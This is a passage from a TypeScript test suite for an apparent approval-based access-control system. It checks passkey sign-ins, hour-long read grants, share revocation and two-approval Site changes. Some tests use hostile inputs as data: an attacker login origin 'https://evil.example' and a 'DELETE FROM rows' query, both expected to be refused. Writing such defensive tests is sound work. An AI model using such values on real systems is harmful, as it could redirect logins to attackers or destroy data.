  scenario("an external machine plugin cannot add another accounts operation", async (f) => {
    withSeats(f);
    f.sites.plugins = [
      {
        plugin: "accounts",
        version: "1.0.0",
        external: true,
        ops: [{ name: "accounts.check", mode: "call", level: "use" }],
      },
    ];
    putCard(
      f.sql,
      card(cardId, { roomId: "garden", placeId: "box", capabilities: { "external:accounts": {} } }),
    );
    f.restart();
    for (const op of ["accounts.check", "accounts.use.max"]) {
      const result = await f.op("kim", op, { cardId });
      expect(result.ok).toBe(false);
      expect(result.askId).toBeUndefined();
    }
    expect(f.requests()).toEqual([]);
  });

  scenario("an ordinary token caller cannot use accounts.login without a passkey", async (f) => {
    withSeats(f);
    f.unshare();
    putMeta(f.sql, IDENTITY_SWITCH_KEY, JSON.stringify({ state: "off" }));
    f.flags.enabled = false;
    f.grant("garden", "bot", { asks: "owner" });
    f.restart();
    const result = await f.op("bot", "accounts.login", { cardId, slotId: "max", key: f.thumbprint });
    expect(result.error?.code).toBe("passkey");
    expect(f.asks()).toEqual([]);
  });

  scenario("asks for the passkey first, then the others, and signs in in the same attempt", async (f) => {
    withSeats(f);
    // Without a fresh passkey nobody is asked.
    expect(await login(f, false)).toMatchObject({ ok: false, error: { code: "passkey" } });
    expect(f.requests()).toEqual([]);
    const { askId } = await login(f, true);
    const seen = await f.view("jo", askId!);
    const lines = seen!.decision!.lines.map((line) => line.text).join("\n");
    expect(lines).toContain('The account "Claude Max" of anthropic');
    expect(lines).toContain("kitshn does not know which one it is, and not whether the old login stays.");
    expect(seen!.decision!.undo).toEqual({ lost: "If the old login goes, kitshn cannot bring it back." });
    await both(f, askId);
    // The passkey is too old by now: it is asked for again, and the approvals still count.
    expect(await login(f, false)).toMatchObject({ ok: false, error: { code: "passkey" } });
    expect(f.requests()).toEqual([null]);
    const opened = await login(f, true);
    expect(opened).toMatchObject({ ok: true, data: { kind: "session" } });
    expect(await f.opens(opened.data)).toMatchObject({ ok: true });
    expect(f.requests()).toEqual(["consumed"]);
    // Each sign-in needs its own approvals.
    expect((await login(f, true)).askId).not.toBe(askId);
  });

  scenario("spends no ordinary approval on a sign-in without a fresh passkey", async (f) => {
    withSeats(f);
    f.unshare();
    f.grant("garden", "kim", { asks: "owner" });
    const used = () =>
      f.sql.exec("SELECT count(*) AS n FROM asks WHERE json_extract(spec,'$.usedAt') IS NOT NULL").one()["n"];
    expect(await login(f, false)).toMatchObject({ ok: false, error: { code: "passkey" } });
    const { askId } = await login(f, true);
    const once = { answer: "approve", duration: "once", targetScope: "card", opScope: "op" };
    expect(await f.op("owner", "ask.answer", { askId, ...once })).toMatchObject({ ok: true });
    expect(await login(f, false)).toMatchObject({ ok: false, error: { code: "passkey" } });
    expect(used()).toBe(0);
    expect(await login(f, true)).toMatchObject({ ok: true, data: { kind: "session" } });
    expect(used()).toBe(1);
  });

  scenario("closes a sign-in whose share is gone before the window opens", async (f) => {
    withSeats(f);
    await both(f, (await login(f, true)).askId);
    const { data } = await login(f, true);
    f.unshare();
    expect(await f.opens(data)).toMatchObject({ ok: false });
  });

  scenario("signs out and configures once each", async (f) => {
    withSeats(f);
    f.share(TWO);
    await once(f, "accounts.logout", { cardId, slotId: "max" }, /The account "Claude Max" of anthropic/);
    expect(f.sites.calls).toEqual(["claude-accounts.logout"]);
    const slots = [{ ...accounts.slots[0]!, label: "Claude Pro" }];
    await once(f, "accounts.configure", { cardId, accounts: { ...accounts, slots } }, /Claude Pro/);
  });

  scenario("asks nobody for what cannot work", async (f) => {
    withSeats(f);
    f.share(TWO);
    const refused = async (op: string, input: object, says: string) => {
      const { error, askId } = await f.op("bot", op, { cardId, ...input });
      expect(askId, op).toBeUndefined();
      expect(error?.message, op).toContain(says);
    };
    await refused("accounts.logout", { slotId: "none" }, "has no account slot none");
    await refused(
      "accounts.configure",
      { accounts: { ...accounts, authOrigins: ["https://evil.example"] } },
      "declares no login origin",
    );
    f.sites.plugins = [];
    f.restart();
    await refused("accounts.logout", { slotId: "max" }, "reports no claude-accounts");
    expect(f.requests()).toEqual([]);
  });
});

describe("a look inside for an hour", () => {
  const LOOK_LINES = [
    "Shows its Jobs, of everybody: what ran, who started it, and how it ended.",
    "Reads what its Jobs wrote, also those of other people.",
    "Shows its settings, its addresses, and its last changes and Jobs. For a machine, those of all its apps.",
    "Shows the memory and processor time that it uses, and its deploys.",
  ];
  const cardId = "app";
  const all = ["jobs.list", "jobs.output", "diagnostics.read", "compose.stats"] as const;
  const look = (f: Fixture, ops: readonly string[] = all, who = "bot") =>
    f.op(who, "card.look", { cardId, ops });
  const jobs = (f: Fixture, who = "bot") => f.op(who, "jobs.list", { cardId });
  const looks = (f: Fixture) => openLooks(f.sql, Date.now());
  const shares = (f: Fixture) => f.sql.exec("SELECT * FROM wires ORDER BY id").toArray();
  const opened = async (f: Fixture, ops?: readonly string[]) => {
    const asked = await look(f, ops);
    expect(asked).toMatchObject(asks);
    await both(f, asked.askId);
    const done = await look(f, ops);
    expect(done).toMatchObject({ ok: true, data: { endsAt: expect.any(Number) } });
    return done.data as { request: string; endsAt: number };
  };

  scenario("opens exactly what its page says, for one hour, on one request", async (f) => {
    const { askId } = await look(f);
    const seen = await f.view("jo", askId!);
    expect(seen).toMatchObject({
      op: "card.look",
      decision: { access: { ms: HOUR }, undo: { lost: expect.stringContaining("stays known") } },
    });
    expect(seen!.decision!.lines.filter(({ kind }) => kind !== "detail").map((line) => line.text)).toEqual([
      ...LOOK_LINES,
    ]);
    expect(looks(f)).toEqual([]);
    const before = shares(f);
    const { request, endsAt } = await opened(f);
    expect(looks(f)).toEqual([{ id: request, caller: "bot", cardId, ops: all, until: endsAt }]);
    // It is no share, so nothing that kitshn does with shares happens to it.
    expect(shares(f)).toEqual(before);
    for (let n = 0; n < 3; n++) expect(await jobs(f)).toMatchObject({ ok: true });
    expect(await f.op("bot", "diagnostics.read", { cardId })).toMatchObject({ ok: true });
    expect(f.requests()).toEqual(["consumed"]);
    // Nothing else: a command still asks, and another person still may not.
    expect(await f.op("bot", "card.set_tags", { cardId, tags: ["archived"] })).toMatchObject(asks);
    expect((await jobs(f, "kim")).ok).toBe(false);
    f.advance(HOUR + 1000);
    expect((await jobs(f)).ok).toBe(false);
    expect(await look(f)).toMatchObject(asks);
  });

  scenario("opens with the first read of any part, which then answers, and so does the rest", async (f) => {
    const asked = await jobs(f);
    expect(asked).toMatchObject(asks);
    // Another part, or the button on the map, joins the same request.
    expect((await f.op("bot", "compose.stats", { cardId })).askId).toBe(asked.askId);
    const seen = await f.view("jo", asked.askId!);
    expect(seen!.op).toBe("card.look");
    await f.approve("owner", asked.askId);
    expect((await jobs(f)).askId).toBe(asked.askId);
    await f.approve("jo", asked.askId);
    expect(looks(f)).toEqual([]);
    expect(await jobs(f)).toMatchObject({ ok: true, data: { jobs: expect.any(Array) } });
    expect(looks(f)).toHaveLength(1);
    expect(await f.op("bot", "diagnostics.read", { cardId })).toMatchObject({ ok: true });
    expect(await f.op("bot", "actions.schedules", { cardId })).toMatchObject({ ok: true });
    expect(f.requests()).toEqual(["consumed"]);
    f.advance(HOUR + 1000);
    expect(await jobs(f)).toMatchObject(asks);
  });

  const HOURS_END: Record<string, (f: Fixture) => unknown> = {
    "somebody removes the share that it rests on": (f) => f.unshare(),
    "that share gets narrower": (f) => f.share(TWO, { level: "view" }),
    "that share needs somebody else": (f) => f.share([approval("jo"), approval("kim")]),
    "that share gets an earlier end": (f) => f.share(TWO, { endsAt: Date.now() + HOUR / 4 }),
    "an approver may not approve any more": (f) => f.sql.exec("DELETE FROM wires WHERE id='jo'"),
    "the card moves to a Room that the share does not reach": (f) =>
      f.sql.exec("UPDATE cards SET room_id='shed' WHERE id='app'"),
    "another token takes the place of the caller": (f) =>
      putMember(f.sql, { kind: "leaf", id: "bot", verifier: "token", externalId: "other", body: {} }),
  };
  for (const [what, happens] of Object.entries(HOURS_END))
    scenario(`ends when ${what}`, async (f) => {
      await opened(f);
      f.changed();
      expect(looks(f)).toHaveLength(1);
      await happens(f);
      f.changed();
      expect(looks(f)).toEqual([]);
      expect((await jobs(f)).ok).toBe(false);
    });

  scenario("ends with the share that it rests on, also before the alarm runs", async (f) => {
    f.share(TWO, { endsAt: Date.now() + HOUR / 4 });
    await opened(f);
    expect(await jobs(f)).toMatchObject({ ok: true });
    f.advance(HOUR / 2);
    expect((await jobs(f)).ok).toBe(false);
    expect(looks(f)).toEqual([]);
  });

  scenario("is nothing that its caller can pass on", async (f) => {
    const { endsAt } = await opened(f);
    // The strongest case: a share of their own lets them share without anybody.
    f.grant("garden", "bot", { ops: ["wire.set", "wire.share", "wire.delete"] });
    const wire = { targetKind: "card", targetId: cardId, level: "control", needsPasskey: false, asks: null };
    for (const [op, input] of [
      ["wire.set", { ...wire, wireId: null, who: "kim", ops: ["jobs.list"], endsAt }],
      ["wire.set", { ...wire, wireId: null, who: "bot", ops: ["jobs.list"], endsAt: null }],
      ["wire.share", { ...wire, who: [{ memberId: "kim" }], ops: ["jobs.list"], endsAt }],
    ] as const) {
      const answer = await f.op("bot", op, input);
      expect(answer.ok, `${op} ${JSON.stringify(input)}`).toBe(false);
      expect(answer.error?.code, JSON.stringify(answer)).not.toBe("internal");
    }
  });

  scenario(
    "ends by a button of the one who looks or of whoever controls the card, and says so",
    async (f) => {
      for (const who of ["bot", "owner", "jo"]) {
        const { request } = await opened(f);
        const end = (as: string) => f.op(as, "card.look_end", { cardId, request });
        expect((await end("kim")).ok).toBe(false);
        const { ok, data } = await end(who);
        expect(ok, who).toBe(true);
        expect(looks(f)).toEqual([]);
        expect((await jobs(f)).ok).toBe(false);
        const summaries = f.sql.exec("SELECT summary FROM changes ORDER BY id DESC LIMIT 2").toArray();
        expect(summaries.map(({ summary }) => summary)).toEqual([
          "card.look_end app",
          expect.stringMatching(/^card\.look app \d+$/),
        ]);
        // Undo brings nothing back, and a second end says that it is over.
        expect((await f.op("owner", "change.undo", { changeId: data.changeId })).ok).toBe(false);
        expect(looks(f)).toEqual([]);
        expect(await end("owner")).toMatchObject({ error: { code: "not-found" } });
      }
    },
  );

  scenario("shows to the one who looks and to whoever controls the card, and to nobody else", async (f) => {
    const { request, endsAt } = await opened(f);
    const seen = (who: string) =>
      readState(f.sql, loadGraph(f.sql), who as MemberId, Date.now()).looks?.map(({ id, until }) => [
        id,
        until,
      ]);
    for (const who of ["bot", "owner", "jo"]) expect(seen(who), who).toEqual([[request, endsAt]]);
    f.shareWith("kim");
    expect(seen("kim")).toBeUndefined();
    // Whoever controls the card only with approvals needs them for the look of somebody else too.
    f.shareAll([{ id: "kims", targetId: "garden", who: "kim", requirements: TWO }]);
    const end = () => f.own("kim", "card.look_end", { cardId, request });
    const { askId } = await end();
    expect(askId).toBeDefined();
    expect(looks(f)).toHaveLength(1);
    await both(f, askId);
    expect(await f.own("kim", "card.look_end", { cardId, request }, { parent: askId! })).toMatchObject({
      ok: true,
    });
    expect(looks(f)).toEqual([]);
  });

  scenario("closes its Sessions when the hour is over, by the alarm alone", async (f) => {
    await opened(f);
    f.advance(HOUR + 1000);
    expect(looks(f)).toEqual([]);
    expect(looksToEnd(f.sql, Date.now())).toHaveLength(1);
    await f.settle();
    expect(looksToEnd(f.sql, Date.now())).toEqual([]);
  });

  scenario("is over for good once somebody switches combined approvals off", async (f) => {
    await opened(f);
    const to = (state: "on" | "off") => {
      putMeta(f.sql, IDENTITY_SWITCH_KEY, JSON.stringify({ state }));
      f.flags.enabled = state === "on";
      f.changed();
    };
    to("off");
    expect(looksToEnd(f.sql, Date.now())).toEqual([]);
    to("on");
    expect(looks(f)).toEqual([]);
    expect(await jobs(f)).toMatchObject(asks);
  });

  scenario("never comes back, whatever does", async (f) => {
    for (const [away, back] of [
      ["UPDATE cards SET room_id='shed' WHERE id='app'", "UPDATE cards SET room_id='garden' WHERE id='app'"],
      ["UPDATE wires SET level='view' WHERE id='jo'", "UPDATE wires SET level='control' WHERE id='jo'"],
    ] as const) {
      await opened(f);
      f.sql.exec(away);
      f.changed();
      f.sql.exec(back);
      f.changed();
      expect(await jobs(f), away).toMatchObject(asks);
      expect(looks(f)).toEqual([]);
    }
  });

  scenario("asks for each read of a workflow run by itself, and opens nothing for another run", async (f) => {
    f.share(TWO, { who: "shop" });
    const read = (run: string, more: object = {}) =>
      f.as({ ...REPO, oidcRunId: run, ...more }, "jobs.list", { cardId });
    const asked = await read("1");
    expect(asked).toMatchObject({ ok: false, askId: expect.any(String) });
    expect((await f.view("jo", asked.askId!))!.op).toBe("jobs.list");
    await both(f, asked.askId);
    const other = await read("2");
    expect(other.ok).toBe(false);
    expect(await read("1")).toMatchObject({ ok: true });
    expect(looks(f)).toEqual([]);
    expect((await read("1", { oidcEvent: "pull_request", oidcPr: "4" })).ok).toBe(false);
    expect((await f.as(REPO, "card.look", { cardId, ops: ["jobs.list"] })).askId).toBeUndefined();
  });

  scenario("asks nobody for a look when a page only looks, and leaves the approvals for a tap", async (f) => {
    f.share(TWO, { who: "kim" });
    const read = (noAsk: boolean, parent?: string) =>
      f.own("kim", "jobs.list", { cardId }, { noAsk, ...(parent ? { parent } : {}) });
    expect(await read(true)).toMatchObject({ ok: false, error: { code: "approval" } });
    expect(f.requests()).toEqual([]);
    const { askId } = await read(false);
    await both(f, askId);
    expect((await read(true)).ok).toBe(false);
    expect(looks(f)).toEqual([]);
    expect(await read(false, askId)).toMatchObject({ ok: true });
  });

  scenario("opens no look for a caller that can hold no share, and no word about the card", async (f) => {
    putMember(f.sql, { kind: "leaf", id: "client", verifier: "oauth", externalId: "client", body: {} });
    f.share(TWO, { who: "client" });
    const { error, askId } = await f.as(CALLERS.oauth.as!, "jobs.list", { cardId });
    expect(askId).toBeUndefined();
    expect(error?.code).toBe("refused");
    f.unshare();
    const without = await jobs(f);
    expect(without.askId).toBeUndefined();
    expect(without.error?.message).not.toContain("look");
    expect(f.requests()).toEqual([]);
  });

  scenario("never lengthens itself, and gives nobody a share for what they can read", async (f) => {
    const { endsAt } = await opened(f, ["jobs.list"]);
    const before = f.requests().length;
    f.advance(HOUR / 2);
    for (const [ops, who] of [
      [["jobs.list"], "bot"],
      [["jobs.list", "jobs.output"], "bot"],
      [["jobs.list"], "jo"],
    ] as const)
      expect(await look(f, ops, who)).toMatchObject({
        ok: false,
        error: { code: "invalid", message: expect.stringContaining("without a look inside: jobs.list") },
      });
    f.grant("garden", "kim", { needsPasskey: true });
    expect((await look(f, ["jobs.list"], "kim")).ok).toBe(false);
    expect(f.requests()).toHaveLength(before);
    expect(looks(f).map(({ until }) => until)).toEqual([endsAt]);
  });

  scenario("asks nobody for what the card does not have", async (f) => {
    expect(await look(f, ["service.logs"])).toMatchObject({
      ok: false,
      error: { code: "invalid", message: expect.stringContaining("nothing for service.logs") },
    });
    expect(f.requests()).toEqual([]);
  });

  scenario(
    "ends at once when somebody removes the share, and gives nothing to a share that covers less",
    async (f) => {
      await opened(f);
      f.unshare();
      f.changed();
      expect((await jobs(f)).ok).toBe(false);
      f.share(TWO, { ops: ["jobs.list"] });
      expect((await look(f, ["jobs.list", "jobs.output"])).askId).toBeUndefined();
      expect(await look(f, ["jobs.list"])).toMatchObject(asks);
    },
  );

  scenario("leaves an ordinary share its own way: each read asks, and a look asks nobody", async (f) => {
    for (const on of [true, false]) {
      f.unshare();
      if (!on) {
        putMeta(f.sql, IDENTITY_SWITCH_KEY, JSON.stringify({ state: "off" }));
        f.flags.enabled = false;
        f.restart();
      }
      f.grant("garden", "kim", { asks: "owner" });
      expect((await look(f, ["jobs.list"], "kim")).askId).toBeUndefined();
      const asked = await f.op("kim", "jobs.list", { cardId });
      expect(asked).toMatchObject({ ok: false, askId: expect.any(String) });
      expect(f.asks().find(({ id }) => id === asked.askId)).toBeDefined();
      if (on) f.share(TWO);
    }
  });
  scenario("reading one's own Job still needs no approval", async (f) => {
    const at = Date.now();
    putJob(f.sql, {
      id: "job1",
      placeId: "box",
      cardId,
      kind: "deploy",
      caller: "bot",
      state: "succeeded",
      progress: {},
      summary: null,
      createdAt: at,
      endedAt: at,
    });
    const mine = await f.op("bot", "jobs.get", { cardId, jobId: "job1" });
    expect(mine, JSON.stringify(mine)).toMatchObject({ ok: true });
    expect(f.requests()).toEqual([]);
  });
  scenario("Pause ends the hour even after Resume", async (f) => {
    await opened(f);
    f.pause(true);
    f.changed();
    f.pause(false);
    f.changed();
    expect(await jobs(f)).toMatchObject(asks);
  });
  scenario("a look does not change how other Cards or commands work", async (f) => {
    await opened(f);
    expect(await f.op("bot", "jobs.list", { cardId: "api" })).toMatchObject(asks);
    expect(await f.op("bot", "card.set_tags", { cardId, tags: ["archived"] })).toMatchObject(asks);
    expect((await f.op("bot", "jobs.list", { cardId: "box" })).ok).toBe(false);
  });
  scenario("a live Compose log still depends on the original end time before the alarm", async (f) => {
    f.sites.plugins = [
      {
        plugin: "compose",
        version: "3.0.0",
        external: false,
        capability: { workload: ["compose"] },
        ops: [{ name: "compose.logs_live", mode: "session", level: "use" }],
      },
    ];
    f.restart();
    f.share(TWO, { endsAt: Date.now() + HOUR / 4 });
    await opened(f, ["compose.logs_live"]);
    const streamed = await f.op("bot", "compose.logs_live", { cardId, key: f.thumbprint });
    expect(streamed).toMatchObject({ ok: true, data: { kind: "session" } });
    expect(await f.opens(streamed.data)).toMatchObject({ ok: true });
    const job = streamed.data.jobId;
    f.report(job, { kind: "start" });
    const revoked = () =>
      currentProjection(f.sql)!.compileOffline(
        (graph) => revokedJobs(f.sql, graph, Date.now(), f.sessionHolds).get("box" as never) ?? [],
      );
    expect(revoked()).toEqual([]);
    f.advance(HOUR / 2);
    const beforeAlarm = revoked();
    f.changed();
    expect(revoked(), "after publishing").toEqual([job]);
    expect(beforeAlarm, "before publishing").toEqual([job]);
  });
  scenario("lockdown ends the hour even after Resume", async (f) => {
    await opened(f);
    putMeta(f.sql, PAUSE_MODE_KEY, "lockdown");
    f.changed();
    f.pause(false);
    f.changed();
    expect(await jobs(f)).toMatchObject(asks);
  });
  scenario("the first share's shorter time also bounds a Pass already issued for live logs", async (f) => {
    f.sites.plugins = [
      {
        plugin: "compose",
        version: "3.0.0",
        external: false,
        capability: { workload: ["compose"] },
        ops: [{ name: "compose.logs_live", mode: "session", level: "use" }],
      },
    ];
    f.restart();
    f.share(TWO, { endsAt: Date.now() + 5000 });
    await opened(f, ["compose.logs_live"]);
    const stream = await f.op("bot", "compose.logs_live", { cardId, key: f.thumbprint });
    expect(stream).toMatchObject({ ok: true, data: { kind: "session" } });
    f.advance(6000);
    expect(await f.opens(stream.data)).toMatchObject({ ok: false });
  });
  scenario("replacing the caller's computer closes its hour", async (f) => {
    machineOf(f);
    f.share(TWO, { who: "studio" });
    const read = () => f.as(CALLERS.place.as!, "jobs.list", { cardId });
    const asked = await read();
    expect(asked).toMatchObject(asks);
    await both(f, asked.askId);
    expect(await read()).toMatchObject({ ok: true });
    machineOf(f, "new.access");
    f.changed();
    const result = await f.as({ verifier: "token", externalId: "new.access" }, "jobs.list", { cardId });
    expect(result, "read by the new computer " + JSON.stringify(result)).toMatchObject(asks);
    expect(looks(f)).toEqual([]);
  });
  scenario("changing the app driver does not add the new driver's logs", async (f) => {
    await opened(f);
    putCard(
      f.sql,
      card(cardId, { roomId: "garden", placeId: "box", capabilities: { workload: { driver: "service" } } }),
    );
    f.changed();
    f.sites.plugins = [
      {
        plugin: "service",
        version: "3.0.0",
        external: false,
        capability: { workload: ["service"] },
        ops: [{ name: "service.logs", mode: "call", level: "use" }],
      },
    ];
    f.restart();
    const logs = (input: object) => f.op("bot", "service.logs", { cardId, ...input });
    expect(await logs({})).toMatchObject(asks);
    // A call that its own input stops asks nobody.
    const before = f.requests().length;
    expect(await f.op("bot", "jobs.get", { cardId, jobId: 1 })).toMatchObject({
      ok: false,
      error: { code: "invalid" },
    });
    expect(f.requests()).toHaveLength(before);
  });
  scenario("an unfinished request can be disowned before the hour starts", async (f) => {
    f.share(TWO, { who: "kim" });
    const asked = await f.own("kim", "jobs.list", { cardId });
    expect(asked).toMatchObject(asks);
    await both(f, asked.askId);
    f.advance(1000);
    const login = await f.post("kim", "/api/identity/capabilities", JSON.stringify({ version: 1 }));
    const { handle } = await login.json<{ handle: string }>();
    const closed = await f.post("kim", "/api/identity/disown", JSON.stringify({ requestId: asked.askId }), {
      "Kitshn-Login": handle,
    });
    expect(closed.status).toBe(200);
    expect((await f.op("kim", "jobs.list", { cardId })).ok).toBe(false);
    expect(looks(f)).toEqual([]);
  });
  scenario("the jobs approval for a workflow is separate from an attested place's", async (f) => {
    machineOf(f);
    f.share(TWO, { who: "shop" });
    putMember(f.sql, {
      kind: "leaf",
      id: "agent",
      verifier: "place",
      externalId: "box/agent:acme/shop",
      body: {},
    });
    f.shareAll([{ id: "also", targetId: "garden", who: "agent", requirements: TWO }]);
    const asked = await f.as(REPO, "jobs.list", { cardId });
    expect(asked).toMatchObject(asks);
    await both(f, asked.askId);
    const other = await f.as({ memberId: "agent" }, "jobs.list", { cardId });
    expect(other).toMatchObject(asks);
    expect(other.askId).not.toBe(asked.askId);
    expect(await f.as(REPO, "jobs.list", { cardId })).toMatchObject({ ok: true });
  });
  for (const op of ["compose.stats", "place.stats", "actions.schedules", "diagnostics.read"] as const)
    scenario("a workflow can request its own " + op, async (f) => {
      f.share(TWO, { who: "shop" });
      putCard(f.sql, card("box", { roomId: "garden", capabilities: { place: {} } }));
      const asked = await f.as(REPO, op, { cardId: op === "place.stats" ? "box" : "app" });
      expect(asked, JSON.stringify(asked)).toMatchObject(asks);
      expect((await f.view("jo", asked.askId!))!.op).toBe(op);
    });
  scenario("a machine look names the disk and deployments of all apps on the machine", async (f) => {
    putCard(f.sql, card("box", { roomId: "garden", capabilities: { place: {} } }));
    const asked = await f.op("bot", "place.stats", { cardId: "box" });
    expect(asked).toMatchObject(asks);
    const lines = (await f.view("jo", asked.askId!))!.decision!.lines.map((line) => line.text);
    expect(lines.join(" ")).toMatch(/disk/i);
    expect(lines.join(" ")).toMatch(/deploy/i);
  });
  scenario("a Jobs list alone does not promise output or schedules", async (f) => {
    f.share(TWO, { ops: ["jobs.list"] });
    const asked = await jobs(f);
    expect(asked).toMatchObject(asks);
    const lines = (await f.view("jo", asked.askId!))!.decision!.lines.map((line) => line.text);
    expect(lines.join(" ")).not.toMatch(/what they wrote|when the next ones run/i);
  });
  scenario("a look ends after its Card goes to Private and is restored", async (f) => {
    await opened(f);
    const moved = await f.op("owner", "card.move", { cardId, toRoomId: "private" });
    expect(moved, JSON.stringify(moved)).toMatchObject({ ok: true });
    const restored = await f.op("owner", "change.undo", { changeId: moved.data.changeId });
    expect(restored, JSON.stringify(restored)).toMatchObject({ ok: true });
    expect(await jobs(f)).toMatchObject(asks);
  });
  scenario("a guest goes away with the last share even while an hour is open", async (f) => {
    putMember(f.sql, {
      kind: "leaf",
      id: "kim",
      verifier: "person",
      externalId: "kim@example.com",
      body: { name: "Kim", guest: true },
    });
    f.share(TWO, { who: "kim" });
    const read = () => f.op("kim", "jobs.list", { cardId: "app" });
    const asked = await read();
    expect(asked, JSON.stringify(asked)).toMatchObject(asks);
    await both(f, asked.askId);
    expect(await read()).toMatchObject({ ok: true });
    f.unshare();
    f.changed();
    expect(f.sql.exec("SELECT id FROM wires WHERE who='kim'").toArray()).toEqual([]);
    expect(f.sql.exec("SELECT id FROM members WHERE id='kim'").toArray()).toEqual([]);
  });
  scenario("a restored Card does not bring back a look", async (f) => {
    const read = () => f.op("bot", "jobs.list", { cardId });
    const asked = await read();
    await both(f, asked.askId);
    expect(await read()).toMatchObject({ ok: true });
    const removed = await f.op("owner", "card.delete", { cardId });
    expect(removed, JSON.stringify(removed)).toMatchObject({ ok: true });
    expect((await read()).ok).toBe(false);
    const restored = await f.op("owner", "change.undo", { changeId: removed.data.changeId });
    expect(restored, JSON.stringify(restored)).toMatchObject({ ok: true });
    expect(await read()).toMatchObject(asks);
  });
});

describe("settings and Site data under a share that needs two approvals", () => {
  const cardId = "site";

  scenario("changes the features and the data of a Site once each", async (f) => {
    const active = { kv: true, state: true, collections: { items: { read: "view", write: "use" } } };
    await once(f, "site.configure", { cardId, active }, /Active Site features/);
    await once(f, "site.kv_set", { cardId, key: "score", value: { best: 4711 } }, /set the key score/);
    await once(f, "site.kv_patch", { cardId, key: "score", patch: { best: 1 } }, /change the key score/);
    await once(f, "site.kv_delete", { cardId, key: "score" }, /delete the key score/);
    const row = { cardId, collection: "items", action: "create", id: "one", data: { name: "Pear" } };
    await once(f, "site.rows_mutate", row, /collection items/);
    await once(
      f,
      "site.import",
      { cardId, snapshot: { version: 1, rows: [] } },
      /every entry of the app with 0 others/,
    );
  });

  scenario("runs one query once, with all that decides what it finds on its page", async (f) => {
    const active = { collections: { items: { read: "view", write: "use" } } };
    expect(await f.op("owner", "site.configure", { cardId, active })).toMatchObject({ ok: true });
    const row = { cardId, collection: "items", action: "create", id: "one", data: { name: "Pear" } };
    expect(await f.op("owner", "site.rows_mutate", row)).toMatchObject({ ok: true });
    const query = {
      cardId,
      sql: "SELECT id FROM rows\nWHERE data_json->>'name' = :name;",
      params: { name: "Pear", n: 1, text: "1", old: false, none: null },
    };
    const asked = await f.op("bot", "site.sql", query);
    const seen = await f.view("jo", asked.askId!);
    // Alone, so nothing in it can look like the words around it.
    expect(seen!.command).toEqual({
      argv: [query.sql],
      query: true,
      facts: [
        { label: "Value name, a text", value: "Pear" },
        { label: "Value n", value: "1" },
        { label: "Value text, a text", value: "1" },
        { label: "Value old", value: "no" },
        { label: "Value none", value: "empty" },
      ],
      variables: [],
      input: "none",
    });
    await both(f, asked.askId);
    const other = await f.op("bot", "site.sql", { ...query, params: { ...query.params, name: "Plum" } });
    expect(other).toMatchObject(asks);
    expect(other.askId).not.toBe(asked.askId);
    expect(await f.op("bot", "site.sql", query)).toMatchObject({ ok: true, data: { rows: [{ id: "one" }] } });
    expect((await f.op("bot", "site.sql", query)).askId).not.toBe(asked.askId);
    const before = f.requests().length;
    for (const [sql, says] of [
      ["SELECT nme FROM rows", "no such column: nme"],
      ["DELETE FROM rows", "SELECT"],
      ["SELECT id FROM rows WHERE id = :one", "The query uses :one"],
    ] as const)
      expect(await f.op("bot", "site.sql", { cardId, sql })).toMatchObject({
        ok: false,
        error: { message: expect.stringContaining(says) },
      });
    expect(f.requests()).toHaveLength(before);
  });

  /** A Site with files, and what a copy of it on two approvals gave the bot. */
  const copied = async (f: Fixture) => {
    // The data of a Site outlives a test, so each one has its own.
    const cardId = crypto.randomUUID();
    putCard(f.sql, card(cardId, { roomId: "garden", capabilities: { workload: { driver: "site" } } }));
    const active = { kv: true, uploads: { enabled: true, create: "use", read: "view" } };
    expect(await f.op("owner", "site.configure", { cardId, active })).toMatchObject({ ok: true });
    const add = async (id: string, body: string) =>
      expect(
        await f.op(
          "owner",
          "site.upload_add",
          {
            cardId,
            id,
            filename: `${id}.txt`,
            contentType: "text/plain",
            sizeBytes: body.length,
            sha256: await sha256(body),
            createdAt: 1,
          },
          body,
        ),
      ).toMatchObject({ ok: true });
    await add("one", "first");
    await add("two", "second");
    const take = () => f.op("bot", "site.export", { cardId });
    const asked = await take();
    expect(asked).toMatchObject(asks);
    await both(f, asked.askId);
    const copy = await take();
    expect(copy).toMatchObject({ ok: true, data: { uploads: [{ id: "one" }, { id: "two" }] } });
    const files = copy.data.files as Record<string, string>;
    const read = (id: string, more: object = {}, who = "bot") =>
      f.op(who, "site.upload_read", { cardId, id, copy: files[id], ...more });
    /** As a page of the Site does it. */
    const remove = (id: string) =>
      (
        (env as unknown as V3Env).SITE_DO!.getByName(cardId) as unknown as DurableObjectStub<SiteDO>
      ).cleanupUpload(id, "control", {
        level: "control",
        principalId: "owner",
      });
    return { cardId, add, take, asked, files, read, remove };
  };
  const text = (body: string) => ({ ok: true, data: { base64: btoa(body), next: null } });
  const no = { ok: false, error: { code: "refused", message: expect.stringContaining("Nobody was asked") } };

  scenario("opens both parts of a large file on the ticket of its copy", async (f) => {
    const { cardId, add, take } = await copied(f);
    const length = 4 * 1024 * 1024;
    await add("three", "a".repeat(length) + "end");
    const request = await take();
    await both(f, request.askId);
    const { data } = await take();
    const read = (offset: number) =>
      f.op("bot", "site.upload_read", { cardId, id: "three", offset, copy: data.files.three });
    const first = await read(0);
    expect(first.data.next).toBe(length);
    expect(atob(first.data.base64) === "a".repeat(length)).toBe(true);
    expect(await read(first.data.next)).toMatchObject(text("end"));
    expect(f.requests()).toEqual(["consumed", "consumed"]);
  });

  scenario("promises no files to a share that does not reach them", async (f) => {
    const { take } = await copied(f);
    f.share(TWO, { ops: ["site.export"] });
    const { askId } = await take();
    expect(askId).toEqual(expect.any(String));
    const { effects } = (await f.view("jo", askId!))!;
    expect(effects.join(" ")).not.toMatch(/For a day after that|all of them/);
    expect(effects).toContain("Files: 2 now, 11 B. The copy holds their names, not the files.");
    await both(f, askId);
    expect(Object.keys((await take()).data).toSorted()).toEqual(["kv", "rows", "uploads", "version"]);
  });

  scenario("says that one file can be read again for a day", async (f) => {
    const { cardId } = await copied(f);
    f.share(TWO, { ops: ["site.upload_read"] });
    const read = () => f.op("bot", "site.upload_read", { cardId, id: "one" });
    const { askId } = await read();
    expect(askId).toEqual(expect.any(String));
    const seen = await f.view("jo", askId!);
    await both(f, askId);
    expect(await read()).toMatchObject(text("first"));
    f.advance(HOUR);
    expect(await read()).toMatchObject(text("first"));
    expect(seen!.effects.join(" ")).toMatch(/a day|24 hours/i);
  });

  scenario("gives one copy, and then each file in it without another request", async (f) => {
    const { asked, files, read, take } = await copied(f);
    expect(Object.keys(files)).toEqual(["one", "two"]);
    for (const [id, body] of [
      ["one", "first"],
      ["two", "second"],
      ["one", "first"],
    ] as const)
      expect(await read(id)).toMatchObject(text(body));
